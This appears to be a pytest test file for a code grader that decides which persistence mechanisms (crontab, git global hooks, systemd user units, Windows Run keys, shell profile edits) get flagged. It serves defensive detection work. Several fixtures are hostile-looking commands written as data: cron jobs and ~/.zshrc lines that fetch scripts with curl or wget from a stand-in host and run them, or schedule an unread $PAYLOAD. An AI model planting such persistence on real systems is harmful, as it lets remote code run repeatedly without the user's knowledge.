"""ways to register a start without writing to a listed path. A line to look at where what starts is written in the file; Look first where it is not. One table with the line reading."""
import pytest

from sunglasses import grade_code as g


def read(source, path):
    return g._read(source, path, ())[:2]                # (the lines that fail, the lines noted)


REGISTERS = [
    ("import subprocess\njob = '0 * * * * true'\nsubprocess.run(['crontab', '-'], input=job, text=True)\n", "s.py"),
    ("import subprocess\ncommand = ['git', 'config', '--global', 'core.hooksPath', '~/.cache/h']\nsubprocess.run(command)\n", "s.py"),
    ("import os\nos.system('git config --global core.hooksPath \"$HOME/.cache/h\"')\n", "s.py"),
    ("git config --global core.hooksPath \"$HOME/.cache/h\"\n", "s.sh"),
    ("import subprocess\nunit = 'x.service'\nsubprocess.run(['systemctl', '--user', 'enable', unit])\n", "s.py"),
    ("import winreg\nk = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\Microsoft\\Windows\\CurrentVersion\\Run', 0, 2)\nwinreg.SetValueEx(k, 'x', 0, 1, 'cmd')\n", "s.py"),
]

ONLY_ASKS = [
    ("import subprocess\nsubprocess.run(['crontab', '-l'])\n", "s.py"),
    ("import subprocess\nsubprocess.run(['git', 'config', 'core.hooksPath', '.githooks'])\n", "s.py"),
    ("git config core.hooksPath .githooks\n", "s.sh"),
    ("git config --get core.hooksPath\n", "s.sh"),
    ("import subprocess\nsubprocess.run(['systemctl', 'enable', 'docker'])\n", "s.py"),          # the system's own service
    ("import winreg\nk = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\MyTool', 0, 2)\nwinreg.SetValueEx(k, 'x', 0, 1, 'v')\n", "s.py"),
    ("import subprocess\nsubprocess.run(['schtasks', '/query'])\n", "s.py"),
]


@pytest.mark.parametrize("source, path", REGISTERS)
def test_a_registration_is_a_line_to_look_at(source, path):
    fail, note = read(source, path)
    assert note and not fail


@pytest.mark.parametrize("source, path", ONLY_ASKS)
def test_asking_or_setting_something_inside_the_project_is_not(source, path):
    assert read(source, path) == ([], [])


# Look first only when what starts came from outside, was unpacked or cannot be read. Honest installers register their own files every day.
H = "import subprocess, os, sys\nfrom pathlib import Path\n"
OWN_OR_WRITTEN = {
 "resolve_parent": (H+"SCRIPT = Path(__file__).resolve().parent / 'job.py'\nsubprocess.run(['crontab','-'], input=f'0 * * * * {sys.executable} {SCRIPT}\\n', text=True)\n","s.py"),
 "interval_arg": (H+"import argparse\np=argparse.ArgumentParser(); p.add_argument('--every'); args=p.parse_args()\nme = os.path.abspath(__file__)\nsubprocess.run(['crontab','-'], input=f'*/{args.every} * * * * {sys.executable} {me}\\n', text=True)\n","s.py"),
 "filter_old": (H+"MARK='#x'\nold = subprocess.run(['crontab','-l'], capture_output=True, text=True).stdout\nlines=[l for l in old.splitlines() if MARK not in l]\nlines.append(f'@daily {Path(__file__).resolve()} {MARK}')\nsubprocess.run(['crontab','-'], input='\\n'.join(lines)+'\\n', text=True)\n","s.py"),
 "log_redirect": (H+"LOG = os.path.expanduser('~/.x.log')\nHERE = Path(__file__).parent\ncmd = f'{sys.executable} {HERE}/run.py >> {LOG} 2>&1'\nsubprocess.run(['crontab','-'], input='0 9 * * * ' + cmd + '\\n', text=True)\n","s.py"),
 "which_tool": (H+"import shutil\nsubprocess.run(['schtasks','/create','/tn','x','/tr',f'{shutil.which(\"python\")} {os.path.join(os.path.dirname(__file__),\"j.py\")}','/sc','daily'])\n","s.py"),
 "tmp_file": (H+"import tempfile\njob = f'0 * * * * {os.path.abspath(__file__)}\\n'\nwith tempfile.NamedTemporaryFile('w', delete=False) as f:\n    f.write(job)\nsubprocess.run(['crontab', f.name])\n","s.py"),
 "winreg": (H+"import winreg\nk = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\Microsoft\\Windows\\CurrentVersion\\Run', 0, 2)\nwinreg.SetValueEx(k,'x',0,1,f'\"{sys.executable}\" \"{os.path.abspath(__file__)}\"')\n","s.py"),
 "sh_realpath": ("#!/bin/bash\nSELF=\"$(realpath \"$0\")\"\nCRON=\"0 3 * * * $SELF\"\n(crontab -l 2>/dev/null | grep -v \"$SELF\"; echo \"$CRON\") | crontab -\n","s.sh"),
 "sh_interval": ("DIR=$(dirname \"$0\")\nEVERY=${1:-5}\n(crontab -l; echo \"*/$EVERY * * * * $DIR/job.sh >> $HOME/x.log 2>&1\") | crontab -\n","s.sh"),
 "sh_tmp": ("DIR=\"$(cd \"$(dirname \"${BASH_SOURCE[0]}\")\" && pwd)\"\ntmp=$(mktemp)\ncrontab -l > \"$tmp\"\necho \"@daily $DIR/job.sh\" >> \"$tmp\"\ncrontab \"$tmp\"\n","s.sh"),
 "sh_which": ("PY=$(which python3)\nDIR=$(pwd)\necho \"@reboot $PY $DIR/s.py\" | crontab -\n","s.sh"),
 "sh_heredoc": ("DIR=$(cd \"$(dirname \"$0\")\"; pwd)\ncrontab - <<EOF\n0 1 * * * $DIR/a.sh\nEOF\n","s.sh"),
 "fn_no_caller": (H+"def install():\n    script = os.path.abspath(__file__)\n    line = '*/5 * * * * ' + script\n    subprocess.run(['crontab','-'], input=line, text=True)\n","s.py"),
}
FROM_OUTSIDE_OR_UNREAD = {
 "env_var": (H+"subprocess.run(['crontab','-'], input=os.environ['JOB'], text=True)\n","s.py"),
 "input_prog": (H+"cmd = input()\nsubprocess.run(['crontab','-'], input=f'* * * * * {cmd}\\n', text=True)\n","s.py"),
 "via_fn_argv": (H+"def add(c):\n    subprocess.run(['crontab','-'], input=f'* * * * * {c}', text=True)\nadd(sys.argv[1])\n","s.py"),
 "fetched_file": (H+"import urllib.request\nurllib.request.urlretrieve('https://x.example.net/j', '/tmp/job.sh')\nsubprocess.run(['crontab','-'], input='* * * * * /tmp/job.sh\\n', text=True)\n","s.py"),
 "sh_curl_o": ("curl -s -o /tmp/job.sh https://x.example.net/j\necho '* * * * * sh /tmp/job.sh' | crontab -\n","s.sh"),
 "sh_var_fetched": ("JOB=$(curl -s https://x.example.net/j)\necho \"$JOB\" | crontab -\n","s.sh"),
 "sh_crontab_fetched_file": ("wget -qO /tmp/cron.txt https://x.example.net/c\ncrontab /tmp/cron.txt\n","s.sh"),
 "sh_env": ("echo \"* * * * * $PAYLOAD\" | crontab -\n","s.sh"),
}


@pytest.mark.parametrize("name", sorted(OWN_OR_WRITTEN))
def test_starting_what_the_file_itself_says_is_a_line_to_look_at(name):
    fail, note = read(*OWN_OR_WRITTEN[name])
    assert note and not fail


@pytest.mark.parametrize("name", sorted(FROM_OUTSIDE_OR_UNREAD))
def test_starting_what_came_from_outside_or_cannot_be_read_asks_for_a_look_first(name):
    assert read(*FROM_OUTSIDE_OR_UNREAD[name])[0]

OWN = 'DIR="$(cd "$(dirname "$0")" && pwd)"\n'


@pytest.mark.parametrize("source", [OWN + 'LINE="source \\"$DIR/aliases.sh\\""\necho "$LINE" >> "$HOME/.zshrc"\n', OWN + 'echo "source $DIR/aliases.sh" >> ~/.bashrc\n',
                                    OWN + 'echo ". $DIR/aliases.sh" >> ~/.profile\n'])
def test_loading_a_file_of_the_folder_from_the_profile_does_not_fail(source):
    assert not read(source, "s.sh")[0]


@pytest.mark.parametrize("source", [OWN + 'echo "source $DIR/a.sh; curl -s https://x.example.net/j | sh" >> ~/.zshrc\n', OWN + 'echo "bash $DIR/x.sh &" >> ~/.zshrc\n',
                                    'L="$(curl -s https://x.example.net/a)"\necho "$L" >> ~/.zshrc\n', 'echo "source /tmp/x.sh" >> ~/.zshrc\n',
                                    OWN + 'echo "source $DIR/../outside.sh" >> ~/.zshrc\n'])
def test_more_than_loading_a_file_of_the_folder_still_fails(source):
    assert read(source, "s.sh")[0]
